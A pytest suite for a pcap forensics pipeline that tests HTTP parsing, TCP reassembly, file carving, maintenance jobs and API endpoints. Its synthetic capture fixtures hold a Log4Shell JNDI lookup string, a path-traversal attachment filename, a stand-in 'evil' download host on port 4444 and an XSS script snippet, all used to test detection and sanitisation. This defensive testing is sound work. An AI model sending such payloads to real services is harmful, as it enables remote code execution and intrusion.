"""Parsers, reassembly, file carving, maintenance jobs and request guards."""

import base64
import gzip
import hashlib
import re
import socket
import struct
from collections import Counter
from datetime import datetime, timedelta, timezone
from pathlib import Path
from uuid import uuid4

import pytest
from starlette.requests import Request
from httpx import ASGITransport, AsyncClient
from sqlalchemy import event, select, text

from core.config import settings
from core.database import async_engine, get_sync_session
from core.request_guards import MAX_TRACKED_CLIENTS, RateLimiter, client_key, limiter
from core.storage import get_storage_backend, validate_pcap_magic
from main import app
from models.investigation import AgentInvestigation
from models.investigation_evidence import InvestigationEvidence
from models.metric import MetricSnapshot
from models.node import MonitoredNode
from models.pcap_analysis import (
    PcapAnalysisRuns,
    PcapArtifacts,
    PcapFlows,
    PcapSeverityScores,
    TcpSessions,
)
from tests.test_pcap_pipeline import build_custom_tcp_packet, build_custom_udp_packet, make_custom_pcap
from workers import maintenance_tasks
from workers.maintenance_tasks import _prune_pcap_evidence, ensure_metric_partitions, reap_stale_analysis_runs
from workers.pcap import limits
from workers.pcap_pipeline import (
    TCPStreamReassembler,
    _ByteBudget,
    _parse_packet_bytes,
    handle_chain_failure,
    iter_capture_packets,
    parse_http_messages,
    pcap_analysis_extract_iocs,
    pcap_analysis_match_cve,
    pcap_analysis_parse_capture,
    pcap_analysis_score_severity,
    pcap_analysis_validate,
)

NOW = datetime(2026, 1, 1, tzinfo=timezone.utc)


# ── HTTP parsing ────────────────────────────────────────────────────────────

def test_pipelined_requests_are_all_parsed_with_headers():
    stream = (
        b"GET /a?x=1&y=2 HTTP/1.1\r\nHost: h.test\r\nUser-Agent: curl/8\r\nCookie: a=1\r\n"
        b"X-Long: first\r\n  second\r\n\r\n"
        b"POST /b HTTP/1.1\r\nHOST: h.test\r\nContent-Length: 5\r\n\r\nhello"
        b"DELETE /c HTTP/1.0\r\n\r\n"
    )
    first, second, third = parse_http_messages(stream)
    assert [m["method"] for m in (first, second, third)] == ["GET", "POST", "DELETE"]
    assert (first["path"], first["query"]) == ("/a", "x=1&y=2")
    assert first["headers"]["user-agent"] == "curl/8"
    assert first["headers"]["cookie"] == "a=1"
    assert first["headers"]["x-long"] == "first second"
    assert first["body"] == b""  # a request without framing never swallows the next one
    assert second["body"] == b"hello" and second["complete"]
    assert third["version"] == "1.0"


def test_chunked_extensions_trailers_then_next_response():
    stream = (
        b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n"
        b"4;name=v\r\nWiki\r\n5\r\npedia\r\n0\r\nX-Checksum: abc\r\n\r\n"
        b"HTTP/1.1 404 Not Found\r\nContent-Length: 2\r\n\r\nno"
    )
    first, second = parse_http_messages(stream)
    assert first["body"] == b"Wikipedia" and first["complete"]
    assert first["trailers"] == {"x-checksum": "abc"}
    assert (second["status_code"], second["body"]) == (404, b"no")


def test_head_100_continue_and_204_have_no_body():
    stream = (
        b"HTTP/1.1 200 OK\r\nContent-Length: 999\r\n\r\n"
        b"HTTP/1.1 100 Continue\r\n\r\n"
        b"HTTP/1.1 204 No Content\r\n\r\n"
        b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"
    )
    messages = parse_http_messages(stream, request_methods=["HEAD", "POST", "GET"])
    assert [m["body"] for m in messages] == [b"", b"", b"", b"ok"]


def test_body_ceiling_truncates_but_keeps_framing():
    stream = (
        b"HTTP/1.1 200 OK\r\nContent-Length: 10\r\n\r\n0123456789"
        b"HTTP/1.1 200 OK\r\nContent-Length: 1\r\n\r\nZ"
    )
    first, second = parse_http_messages(stream, max_body=4)
    assert (first["body"], first["truncated"], first["content_length"]) == (b"0123", True, 10)
    assert second["body"] == b"Z"


def test_oversized_header_block_is_skipped_and_parsing_resumes():
    stream = b"GET /big HTTP/1.1\r\nX: " + b"a" * 70_000 + b"\r\n\r\nGET /next HTTP/1.1\r\n\r\n"
    assert [m["uri"] for m in parse_http_messages(stream)] == ["/next"]


def test_incomplete_bodies_are_flagged():
    short = parse_http_messages(b"HTTP/1.1 200 OK\r\nContent-Length: 9\r\n\r\nabc")[0]
    assert short["complete"] is False
    cut_chunk = parse_http_messages(b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n8\r\nabc")[0]
    assert (cut_chunk["body"], cut_chunk["complete"]) == (b"abc", False)
    until_close = b"HTTP/1.1 200 OK\r\n\r\ndata"
    assert parse_http_messages(until_close)[0]["complete"] is False
    assert parse_http_messages(until_close, stream_closed=True)[0]["complete"] is True


def test_gzip_content_encoding_is_decoded_with_a_ceiling():
    packed = gzip.compress(b"A" * 5000)
    stream = b"HTTP/1.1 200 OK\r\nContent-Encoding: gzip\r\nContent-Length: %d\r\n\r\n%s" % (len(packed), packed)
    assert parse_http_messages(stream)[0]["body"] == b"A" * 5000
    bomb = parse_http_messages(stream, max_body=100)[0]
    assert len(bomb["body"]) == 100 and bomb["truncated"]


# ── Reassembly ──────────────────────────────────────────────────────────────

def _segment(seq, payload):
    return {"timestamp": NOW, "seq": seq, "payload": payload, "flags": {}}


def test_reassembly_out_of_order_overlap_and_sequence_wraparound():
    r = TCPStreamReassembler()
    start = 0xFFFFFFFE
    r.add_packet(_segment(start, b"ab"), True)
    r.add_packet(_segment(2, b"ef"), True)       # arrives early
    r.add_packet(_segment(0, b"cd"), True)       # fills the gap across the wrap
    r.add_packet(_segment(1, b"defg"), True)     # overlaps, one new byte
    r.finalize()
    assert bytes(r.client_stream) == b"abcdefg"
    assert r.missing_bytes == 0


def test_reassembly_never_splices_across_a_gap_and_bounds_buffers():
    budget = _ByteBudget(1024)
    r = TCPStreamReassembler(max_ooo_bytes=10, budget=budget)
    r.add_packet(_segment(100, b"head"), True)
    r.add_packet(_segment(110, b"12345678"), True)   # 8 bytes held, 6-byte gap
    r.add_packet(_segment(130, b"abcdefgh"), True)   # would exceed 10 held bytes
    assert r.client_ooo_held == 8 and r.ooo_dropped_bytes == 8
    r.finalize()
    assert bytes(r.client_stream) == b"head"
    assert r.missing_bytes == 6
    assert budget.used == len(r.client_stream)


# ── Native packet decoding ─────────────────────────────────────────────────

def _ipv4_tcp(payload: bytes) -> bytes:
    tcp = struct.pack("!HHIIHHHH", 1111, 80, 5, 0, (5 << 12) | 0x18, 100, 0, 0) + payload
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), 1, 0x4000, 64, 6, 0,
                     socket.inet_aton("10.0.0.1"), socket.inet_aton("10.0.0.2"))
    return ip + tcp


def test_ethernet_padding_never_enters_the_stream():
    frame = b"\x00" * 12 + b"\x08\x00" + _ipv4_tcp(b"hi") + b"\x00" * 6
    assert _parse_packet_bytes(frame, 1, NOW, len(frame))["payload"] == b"hi"


@pytest.mark.parametrize("linktype,header", [
    (113, b"\x00" * 14 + b"\x08\x00"),
    (276, b"\x08\x00" + b"\x00" * 18),
])
def test_linux_cooked_captures_from_interface_any(linktype, header):
    frame = header + _ipv4_tcp(b"data")
    parsed = _parse_packet_bytes(frame, linktype, NOW, len(frame))
    assert (parsed["src_ip"], parsed["dst_port"], parsed["payload"]) == ("10.0.0.1", 80, b"data")


def test_ipv6_extension_headers_resolve_the_upper_layer():
    udp = struct.pack("!HHHH", 5000, 53, 11, 0) + b"abc"
    hop_by_hop = bytes([60, 0]) + b"\x00" * 6
    destination = bytes([17, 0]) + b"\x00" * 6
    body = hop_by_hop + destination + udp
    ip6 = struct.pack("!IHBB", 6 << 28, len(body), 0, 64) + b"\x00" * 15 + b"\x01" + b"\x00" * 15 + b"\x02"
    parsed = _parse_packet_bytes(ip6 + body, 101, NOW, len(ip6 + body))
    assert (parsed["protocol"], parsed["dst_port"], parsed["payload"]) == ("udp", 53, b"abc")


def test_pcapng_is_read_through_the_same_decoder(tmp_path):
    def block(kind, body):
        body += b"\x00" * (-len(body) % 4)
        return struct.pack("<II", kind, len(body) + 12) + body + struct.pack("<I", len(body) + 12)

    frame = b"\x00" * 12 + b"\x08\x00" + _ipv4_tcp(b"ng")
    capture = (
        block(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1))
        + block(1, struct.pack("<HHI", 1, 0, 4096))
        + block(6, struct.pack("<IIIII", 0, 0, 1000, len(frame), len(frame)) + frame)
    )
    path = tmp_path / "capture.pcapng"
    path.write_bytes(capture)
    assert validate_pcap_magic(path, "none")[:4] == b"\x0a\x0d\x0d\x0a"
    packets = list(iter_capture_packets(path))
    assert [p["payload"] for p in packets] == [b"ng"]


def test_magic_validation_rejects_other_files(tmp_path):
    path = tmp_path / "x.pcap"
    path.write_bytes(b"PK\x03\x04 definitely a zip")
    with pytest.raises(ValueError):
        validate_pcap_magic(path, "none")


# ── End to end ──────────────────────────────────────────────────────────────

def _seed_run(tmp_path, monkeypatch, capture: bytes, *, status="pending", started_at=None, progress=None):
    monkeypatch.setattr(settings, "PCAP_STORAGE_DIR", tmp_path)
    name = f"{uuid4().hex}.pcap"
    (tmp_path / name).write_bytes(capture)
    with get_sync_session() as session:
        node = MonitoredNode(hostname=f"forensics-{uuid4().hex[:8]}", collector_url="http://127.0.0.1:20000", active=False)
        session.add(node)
        session.flush()
        inv = AgentInvestigation(node_id=node.id, trigger_type="manual", status="complete")
        session.add(inv)
        session.flush()
        evidence = InvestigationEvidence(
            investigation_id=inv.id, node_id=node.id, evidence_type="pcap_collection",
            file_name=name, storage_key=name, status="complete",
        )
        session.add(evidence)
        session.flush()
        run_id = uuid4().hex
        session.add(PcapAnalysisRuns(
            run_id=run_id, evidence_id=evidence.id, investigation_id=inv.id, node_id=node.id,
            status=status, started_at=started_at or datetime.now(timezone.utc), step_progress=progress,
        ))
        session.commit()
        return evidence.id, inv.id, run_id


def _conversation(client_port, server_port, client_data: bytes, server_data: bytes, split=700):
    """Handshake plus both payloads cut into segments, server segments swapped out of order."""
    c, s = "192.168.5.10", "203.0.113.7"
    packets = [
        build_custom_tcp_packet(c, s, client_port, server_port, 100, 0, 0x02),
        build_custom_tcp_packet(s, c, server_port, client_port, 900, 101, 0x12),
        build_custom_tcp_packet(c, s, client_port, server_port, 101, 901, 0x10),
        build_custom_tcp_packet(c, s, client_port, server_port, 101, 901, 0x18, client_data),
    ]
    segments = [
        build_custom_tcp_packet(s, c, server_port, client_port, 901 + i, 101, 0x18, server_data[i:i + split])
        for i in range(0, len(server_data), split)
    ]
    if len(segments) > 2:
        segments[1], segments[2] = segments[2], segments[1]
    return packets + segments


def _dns_query(name: bytes) -> bytes:
    labels = b"".join(bytes([len(part)]) + part for part in name.split(b"."))
    return struct.pack("!HHHHHH", 7, 0x0100, 1, 0, 0, 0) + labels + b"\x00" + struct.pack("!HH", 1, 1)


def test_keep_alive_files_are_carved_hashed_and_stored(tmp_path, monkeypatch):
    elf = b"\x7fELF" + bytes(range(256)) * 12
    script = b"#!/bin/sh\necho pwned\n"
    requests = (
        b"GET /tool HTTP/1.1\r\nHost: files.evil.test:4444\r\n\r\n"
        b"GET /dl?id=2 HTTP/1.1\r\nHost: files.evil.test:4444\r\n\r\n"
        b"POST /login HTTP/1.1\r\nHost: files.evil.test:4444\r\nContent-Length: 26\r\n\r\nq=${jndi:ldap://x.test/a} "
    )
    responses = (
        b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n\r\n%s" % (len(elf), elf)
        + b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Disposition: attachment; filename=\"../../etc/run.sh\"\r\n"
          b"Transfer-Encoding: chunked\r\n\r\n%x\r\n%s\r\n0\r\n\r\n" % (len(script), script)
        + b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 9\r\n\r\n<p>no</p>\x00"[:-1]
    )
    dns = _dns_query(b"tcp.example.test")
    framed = struct.pack("!H", len(dns)) + dns
    packets = _conversation(50000, 4444, requests, responses)  # non-standard port
    packets += _conversation(50001, 53, framed * 2, b"")
    packets.append(build_custom_udp_packet("192.168.5.10", "9.9.9.9", 5353, 53, _dns_query(b"udp.example.test")))
    ev_id, _inv, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap(packets))

    result = pcap_analysis_validate(ev_id, run_id)
    for stage in (pcap_analysis_parse_capture, pcap_analysis_extract_iocs, pcap_analysis_match_cve,
                  pcap_analysis_score_severity):
        result = stage(result, run_id=run_id)

    with get_sync_session() as session:
        artifacts = session.execute(
            select(PcapArtifacts).where(PcapArtifacts.run_id == run_id).order_by(PcapArtifacts.id)
        ).scalars().all()
        run = session.execute(select(PcapAnalysisRuns).where(PcapAnalysisRuns.run_id == run_id)).scalar_one()
        score = session.execute(select(PcapSeverityScores).where(PcapSeverityScores.run_id == run_id)).scalar_one()

    by_type: dict[str, list] = {}
    for artifact in artifacts:
        by_type.setdefault(artifact.artifact_type, []).append(artifact)
    assert [a.metadata_json["method"] for a in by_type["http_request"]] == ["GET", "GET", "POST"]

    binary, shell = by_type["http_file"]
    assert binary.filename == f"carved-{hashlib.sha256(elf).hexdigest()[:12]}.elf"  # "/tool" has no extension
    assert binary.detected_type == "application/x-executable"
    assert (binary.sha256, binary.md5) == (hashlib.sha256(elf).hexdigest(), hashlib.md5(elf).hexdigest())
    assert get_storage_backend().get_artifact(binary.storage_key) == elf
    assert binary.storage_key.startswith(f"analysis-{run_id}/")
    assert binary.session_id and binary.flow_id and binary.is_complete
    assert shell.filename == "run.sh"  # traversal components are stripped
    assert get_storage_backend().get_artifact(shell.storage_key) == script
    assert len(by_type["http_response"]) == 1

    dns_names = sorted((a.metadata_json["transport"], a.metadata_json["query_name"]) for a in by_type["dns_query"])
    assert dns_names == [("tcp", "tcp.example.test")] * 2 + [("udp", "udp.example.test")]

    assert run.status == "complete"
    assert run.engine_versions["display_string"].startswith("Palantir Native DPI")
    assert set(run.step_durations) == {
        "validate", "extract_flows", "reconstruct_sessions", "carve_artifacts",
        "extract_iocs", "match_cve", "score_severity",
    }
    assert all(0 <= seconds < 60 for seconds in run.step_durations.values())

    titles = " | ".join(f["title"] for f in score.top_risk_factors)
    assert "CVE-2021-44228" in titles and "HTTP request body" in titles
    assert titles.count("CVE-2021-44228:") == 1  # one factor per match; the exploit-attempt finding is separate
    assert titles.count("Exploit attempt: CVE-2021-44228") == 1
    assert "watch-listed port(s) in use: 4444" in titles
    assert sum(f["points"] for f in score.top_risk_factors) == round(float(score.overall_score) * 10)
    for invented in ("Rapid Reset", "beaconing", "Suricata", "baseline"):
        assert invented not in titles


def test_risk_factors_claim_nothing_without_evidence(tmp_path, monkeypatch):
    packets = _conversation(50100, 80, b"GET / HTTP/1.1\r\n\r\n", b"HTTP/1.1 204 No Content\r\n\r\n")
    ev_id, _inv, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap(packets))
    result = pcap_analysis_parse_capture(ev_id, run_id=run_id)
    for stage in (pcap_analysis_extract_iocs, pcap_analysis_match_cve, pcap_analysis_score_severity):
        result = stage(result, run_id=run_id)
    with get_sync_session() as session:
        score = session.execute(select(PcapSeverityScores).where(PcapSeverityScores.run_id == run_id)).scalar_one()
    assert all("4444" not in f["title"] for f in score.top_risk_factors)
    # Nothing here is evidence, so nothing may score.
    assert all(f["points"] == 0 for f in score.top_risk_factors) and float(score.overall_score) == 0


def test_capped_results_are_recorded_instead_of_looking_complete(tmp_path, monkeypatch):
    packets = _conversation(
        50300, 80, b"GET /a HTTP/1.1\r\n\r\n" * 3,
        b"HTTP/1.1 200 OK\r\nContent-Length: 600\r\n\r\n" + b"x" * 600,
    )
    ev_id, _inv, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap(packets))
    monkeypatch.setattr(limits, "_STREAM_BUDGET_BYTES", 200)
    monkeypatch.setattr(limits, "_MAX_ARTIFACTS_PER_RUN", 1)
    pcap_analysis_parse_capture(ev_id, run_id=run_id)
    with get_sync_session() as session:
        run = session.execute(select(PcapAnalysisRuns).where(PcapAnalysisRuns.run_id == run_id)).scalar_one()
        confidence = session.execute(select(TcpSessions.confidence).where(TcpSessions.run_id == run_id)).scalar_one()
    assert run.result_limits["capped_streams"] == 1
    assert confidence == "medium"
    assert run.result_limits["artifacts_dropped"] >= 1


def _numbered_dns_query(number: int) -> bytes:
    name = b"host%03d" % number
    return number.to_bytes(2, "big") + b"\x01\x00\x00\x01" + b"\x00" * 6 + bytes([len(name)]) + name + b"\x04test\x00\x00\x01\x00\x01"


@pytest.mark.parametrize("web, expected", [(True, {"dns_query": 4, "http_request": 1, "http_response": 1}),
                                           (False, {"dns_query": 6})])
def test_a_dns_flood_does_not_push_web_records_out(tmp_path, monkeypatch, web, expected):
    packets = [build_custom_udp_packet("192.168.5.10", "192.168.5.1", 40000, 53, _numbered_dns_query(n)) for n in range(20)]
    if web:
        packets += _conversation(50300, 80, b"GET /a HTTP/1.1\r\nHost: h.test\r\n\r\n", b"HTTP/1.1 204 No Content\r\n\r\n")
    ev_id, _inv, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap(packets))
    monkeypatch.setattr(limits, "_MAX_ARTIFACTS_PER_RUN", 6)
    pcap_analysis_parse_capture(ev_id, run_id=run_id)
    with get_sync_session() as session:
        stored = Counter(session.execute(select(PcapArtifacts.artifact_type).where(PcapArtifacts.run_id == run_id)).scalars())
    assert stored == expected


def test_connection_flood_is_capped_and_recorded(tmp_path, monkeypatch):
    packets = _conversation(50400, 80, b"GET /a HTTP/1.1\r\n\r\n", b"HTTP/1.1 204 No Content\r\n\r\n") \
        + _conversation(50401, 80, b"GET /b HTTP/1.1\r\n\r\n", b"HTTP/1.1 204 No Content\r\n\r\n")
    ev_id, _inv, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap(packets))
    monkeypatch.setattr(limits, "_MAX_FLOWS_PER_RUN", 1)
    result = pcap_analysis_parse_capture(ev_id, run_id=run_id)
    with get_sync_session() as session:
        run = session.execute(select(PcapAnalysisRuns).where(PcapAnalysisRuns.run_id == run_id)).scalar_one()
    assert result["flow_count"] == 1 and result["session_count"] == 1
    assert run.result_limits["packets_over_connection_cap"] > 0


def test_waiting_runs_are_told_apart_from_executing_ones():
    waiting = maintenance_tasks._is_waiting_for_worker
    assert waiting(PcapAnalysisRuns(status="pending"))
    assert waiting(PcapAnalysisRuns(status="running", current_step="validate", step_durations={"validate": 0.1}))
    assert not waiting(PcapAnalysisRuns(status="running", current_step="extract_flows", step_durations={"validate": 0.1}))


def test_rollback_keeps_the_real_error_when_celery_passes_a_task_id(tmp_path, monkeypatch):
    ev_id, _inv, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap([]))
    with pytest.raises(ValueError):
        pcap_analysis_parse_capture(ev_id, run_id=run_id)
    handle_chain_failure(str(uuid4()), run_id=run_id, evidence_id=ev_id)
    with get_sync_session() as session:
        run = session.execute(select(PcapAnalysisRuns).where(PcapAnalysisRuns.run_id == run_id)).scalar_one()
    assert run.status == "rolled_back" and run.error_step == "extract_flows"
    assert run.error_message == "No supported network flows could be extracted from this capture"
    assert run.exit_code == "1 (PIPELINE_ERROR)"


# ── Maintenance jobs ────────────────────────────────────────────────────────

def test_reaper_rolls_back_only_runs_without_a_recent_heartbeat(tmp_path, monkeypatch):
    old = datetime.now(timezone.utc) - timedelta(hours=2)
    reruns = []
    monkeypatch.setattr(maintenance_tasks, "start_pcap_analysis", lambda evidence_id, **kw: reruns.append(kw))
    monkeypatch.setattr(maintenance_tasks, "active_task_text", lambda: "")
    _, _, alive = _seed_run(
        tmp_path, monkeypatch, b"", status="running", started_at=old,
        progress={"heartbeat_at": datetime.now(timezone.utc).isoformat()},
    )
    _, _, queued = _seed_run(tmp_path, monkeypatch, b"", status="pending", started_at=old)
    monkeypatch.setattr(maintenance_tasks, "_pipeline_is_active", lambda *_: True)
    assert queued not in reap_stale_analysis_runs()  # workers are busy, so it is only waiting

    _, _, dead = _seed_run(tmp_path, monkeypatch, b"", status="running", started_at=old)
    staged, _ = get_storage_backend().save_artifact(f"analysis-{dead}", b"partial", "bin")
    monkeypatch.setattr(maintenance_tasks, "_pipeline_is_active", lambda *_: False)
    reaped = reap_stale_analysis_runs()
    assert queued in reaped  # idle workers and still pending means the task was lost

    assert dead in reaped and alive not in reaped
    assert not (tmp_path / staged).exists()
    with get_sync_session() as session:
        rows = dict(session.execute(
            select(PcapAnalysisRuns.run_id, PcapAnalysisRuns.status)
            .where(PcapAnalysisRuns.run_id.in_((dead, alive)))
        ).all())
    assert rows == {dead: "rolled_back", alive: "running"}
    with pytest.raises(RuntimeError, match="refusing"):
        pcap_analysis_parse_capture(0, run_id=dead)  # a redelivered task cannot revive it


@pytest.mark.parametrize("case", ["dead", "worker_still_has_it", "fresh_heartbeat", "queued_not_started"])
def test_a_forced_rerun_replaces_only_a_run_that_is_really_dead(tmp_path, monkeypatch, case):
    from workers.pcap_pipeline import start_pcap_analysis

    ten_minutes_ago = datetime.now(timezone.utc) - timedelta(minutes=10)
    status = "pending" if case == "queued_not_started" else "running"
    progress = {"heartbeat_at": datetime.now(timezone.utc).isoformat()} if case == "fresh_heartbeat" else None
    ev_id, _inv, run_id = _seed_run(tmp_path, monkeypatch, b"", status=status, started_at=ten_minutes_ago, progress=progress)
    monkeypatch.setattr(maintenance_tasks, "active_task_text", lambda: f"parse|[]|{{'run_id': '{run_id}'}}|" if case == "worker_still_has_it" else "")
    with get_sync_session() as session:
        evidence = session.get(InvestigationEvidence, ev_id)
        evidence.sha256 = None
        session.commit()

    result = start_pcap_analysis(ev_id, force=True)

    with get_sync_session() as session:
        old = session.execute(select(PcapAnalysisRuns).where(PcapAnalysisRuns.run_id == run_id)).scalar_one()
    if case == "dead":
        assert result["reused"] is False and result["run_id"] != run_id
        assert old.status == "rolled_back" and old.exit_code == "SUPERSEDED"
    else:
        assert result["reused"] is True and result["run_id"] == run_id and old.status == status


def test_prune_expires_capture_carved_files_and_empty_directories(tmp_path, monkeypatch):
    ev_id, _inv, run_id = _seed_run(tmp_path, monkeypatch, b"capture", status="complete")
    key, digest = get_storage_backend().save_artifact(f"analysis-{run_id}", b"carved", "bin")
    now = datetime.now(timezone.utc)
    with get_sync_session() as session:
        evidence = session.get(InvestigationEvidence, ev_id)
        evidence.uploaded_at = now - timedelta(days=settings.PCAP_EVIDENCE_RETENTION_DAYS + 1)
        capture_path = tmp_path / evidence.storage_key
        session.add(PcapArtifacts(
            run_id=run_id, evidence_id=ev_id, artifact_type="http_file",
            storage_key=key, sha256=digest, size_bytes=6,
        ))
        session.commit()
    empty = tmp_path / "99" / "99"
    empty.mkdir(parents=True)

    with get_sync_session() as session:
        # The shared test database holds other rows; their files are not in tmp_path.
        _prune_pcap_evidence(session, now + timedelta(days=2))
        assert not capture_path.exists() and not (tmp_path / key).exists()
        assert not empty.exists()
        artifact = session.execute(select(PcapArtifacts).where(PcapArtifacts.run_id == run_id)).scalar_one()
        assert artifact.storage_key is None
        session.rollback()


def test_prune_marks_rows_before_deleting_files(tmp_path, monkeypatch):
    ev_id, _inv, _run = _seed_run(tmp_path, monkeypatch, b"capture", status="complete")
    now = datetime.now(timezone.utc)
    with get_sync_session() as session:
        evidence = session.get(InvestigationEvidence, ev_id)
        evidence.uploaded_at = now - timedelta(days=settings.PCAP_EVIDENCE_RETENTION_DAYS + 1)
        capture_path = tmp_path / evidence.storage_key
        session.commit()
    real_unlink = Path.unlink

    def failing_unlink(self, *args, **kwargs):
        if self == capture_path:
            raise OSError("disk error")
        return real_unlink(self, *args, **kwargs)

    monkeypatch.setattr(Path, "unlink", failing_unlink)
    with get_sync_session() as session:
        _prune_pcap_evidence(session, now)
    with get_sync_session() as session:  # a fresh session: only committed state counts
        assert session.get(InvestigationEvidence, ev_id).status == "unavailable"
    assert capture_path.exists()  # an orphan the daily sweep removes, not a row pointing at a missing file


def test_prune_marks_a_capture_whose_file_has_vanished_as_unavailable(tmp_path, monkeypatch):
    # Found live: 335 rows said "complete" for files that were gone, so the screen and the API kept offering captures that were not there.
    kept, _inv, _run = _seed_run(tmp_path, monkeypatch, b"capture-one", status="complete")
    lost, _inv2, _run2 = _seed_run(tmp_path, monkeypatch, b"capture-two", status="complete")
    with get_sync_session() as session:
        (tmp_path / session.get(InvestigationEvidence, lost).storage_key).unlink()
    with get_sync_session() as session:
        _prune_pcap_evidence(session, datetime.now(timezone.utc))
    with get_sync_session() as session:
        gone, still = session.get(InvestigationEvidence, lost), session.get(InvestigationEvidence, kept)
        assert (gone.status, gone.storage_key) == ("unavailable", None) and "missing" in gone.error_message
        assert still.status == "complete" and still.storage_key


def test_prune_leaves_every_row_alone_when_no_file_at_all_can_be_found(tmp_path, monkeypatch):
    # An unmounted or empty storage volume must not turn the whole history into "unavailable".
    ids = [_seed_run(tmp_path, monkeypatch, f"capture-{n}".encode(), status="complete")[0] for n in range(2)]
    with get_sync_session() as session:
        for ev_id in ids:
            (tmp_path / session.get(InvestigationEvidence, ev_id).storage_key).unlink()
    with get_sync_session() as session:
        _prune_pcap_evidence(session, datetime.now(timezone.utc))
    with get_sync_session() as session:
        assert {session.get(InvestigationEvidence, ev_id).status for ev_id in ids} == {"complete"}


def test_rate_limit_ignores_forwarded_for_from_public_peers_and_bounds_memory():
    def request(peer, forwarded):
        return Request({"type": "http", "client": (peer, 1), "headers": [(b"x-forwarded-for", forwarded.encode())]})

    assert client_key(request("10.213.77.5", "198.51.100.7")) == "198.51.100.7"  # our proxy
    assert client_key(request("192.168.1.50", "198.51.100.7")) == "192.168.1.50"  # a LAN caller cannot rename itself
    assert client_key(request("8.8.8.8", "198.51.100.7")) == "8.8.8.8"  # a caller on the open port
    window = RateLimiter()
    for index in range(MAX_TRACKED_CLIENTS + 50):
        window.retry_after(f"fake-{index}", 10, 120.0)
    assert len(window.hits) <= MAX_TRACKED_CLIENTS + 1


def test_metric_partitions_are_created_and_drain_the_default_partition():
    future = datetime(2031, 3, 15, tzinfo=timezone.utc)
    names = ["metric_snapshots_y2031m03", "metric_snapshots_y2031m04"]
    with get_sync_session() as session:
        node = MonitoredNode(hostname=f"partition-{uuid4().hex[:8]}", collector_url="http://127.0.0.1:20000", active=False)
        session.add(node)
        session.flush()
        row = MetricSnapshot(node_id=node.id, collected_at=future, category="system", data={})
        session.add(row)
        session.commit()
        node_id = node.id
    try:
        with get_sync_session() as session:
            ensure_metric_partitions(session, future, months_ahead=1)
            assert ensure_metric_partitions(session, future, months_ahead=1) == []  # idempotent
            location = session.execute(
                text("SELECT tableoid::regclass::text FROM metric_snapshots WHERE node_id = :id"), {"id": node_id}
            ).scalar_one()
        assert location == names[0]
    finally:
        with get_sync_session() as session:
            session.execute(text("DELETE FROM metric_snapshots WHERE node_id = :id"), {"id": node_id})
            for name in names:
                session.execute(text(f"DROP TABLE IF EXISTS {name}"))
            session.execute(text("DELETE FROM monitored_nodes WHERE id = :id"), {"id": node_id})
            session.commit()


# ── API ─────────────────────────────────────────────────────────────────────

def _client(**headers) -> AsyncClient:
    return AsyncClient(transport=ASGITransport(app=app), base_url="http://test", headers=headers)


def _read_auth(monkeypatch) -> dict[str, str]:
    token = "r" * 40
    monkeypatch.setattr(settings, "PALANTIR_API_READ_TOKEN", token)
    return {"Authorization": f"Bearer {token}"}


def _analyst_auth(monkeypatch) -> dict[str, str]:
    """Downloads, streams and exports take evidence out of the system, so they need more than a read token."""
    token = "n" * 40
    monkeypatch.setattr(settings, "PALANTIR_API_ANALYST_TOKEN", token)
    return {"Authorization": f"Bearer {token}"}


@pytest.mark.asyncio
async def test_analysis_detail_is_aggregated_and_download_is_never_rendered(tmp_path, monkeypatch):
    html = b"<!doctype html><script>alert(1)</script>"
    packets = _conversation(
        50200, 80, b"GET /x.html HTTP/1.1\r\nHost: h.test\r\n\r\n",
        b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: %d\r\n\r\n%s" % (len(html), html),
    )
    ev_id, inv_id, run_id = _seed_run(tmp_path, monkeypatch, make_custom_pcap(packets))
    pcap_analysis_parse_capture(ev_id, run_id=run_id)
    queries: list[str] = []
    record = lambda *args: queries.append(args[2])
    event.listen(async_engine.sync_engine, "before_cursor_execute", record)
    try:
        async with _client(**_analyst_auth(monkeypatch)) as client:
            response = await client.get(
                f"/api/v1/investigations/{inv_id}/analysis/{run_id}", params={"include_records": False}
            )
            assert response.status_code == 200
            assert len(queries) <= 6, queries  # was 14+ sequential round trips
            body = response.json()
            assert body["counts"] == {"flows": 1, "sessions": 1, "artifacts": 2, "iocs": 0, "cve_matches": 0}
            assert body["metrics_summary"]["flows"]["tcp"] == 1
            pcap_analysis_extract_iocs(ev_id, run_id=run_id)
            enriched = await client.get(f"/api/v1/investigations/{inv_id}/analysis/{run_id}")
            assert enriched.json()["metrics_summary"]["iocs"]["threats"] == 0  # no intel provider ran

            listed = await client.get(f"/api/v1/investigations/{inv_id}/analysis/{run_id}/collections/artifacts")
            carved = next(a for a in listed.json()["items"] if a["artifact_type"] == "http_response")
            assert carved["md5"] == hashlib.md5(html).hexdigest()
            assert carved["session_id"] and carved["flow_id"]
            download = await client.get(
                f"/api/v1/investigations/{inv_id}/analysis/{run_id}/artifacts/{carved['id']}/download"
            )
            assert download.content == html
            assert download.headers["content-type"] == "application/octet-stream"
            assert download.headers["content-disposition"].startswith("attachment")

            found = await client.get("/api/v1/investigations", params={"limit": 500})
            assert next(i for i in found.json() if i["id"] == inv_id)["evidence_count"] == 1

            with_capture = await client.get("/api/v1/investigations/search", params={"has_evidence": True, "limit": 500})
            assert all(i["evidence_count"] > 0 for i in with_capture.json()["items"])
            assert inv_id in [i["id"] for i in with_capture.json()["items"]]

            pivot = await client.get(
                "/api/v1/investigations/forensics/pivot", params={"query": "203.0.113.7", "run_id": run_id}
            )
            assert pivot.status_code == 200
            assert pivot.json()["hits"] == 1 and "confidence" not in pivot.json()
            not_an_ip = await client.get("/api/v1/investigations/forensics/pivot", params={"query": "evil.test"})
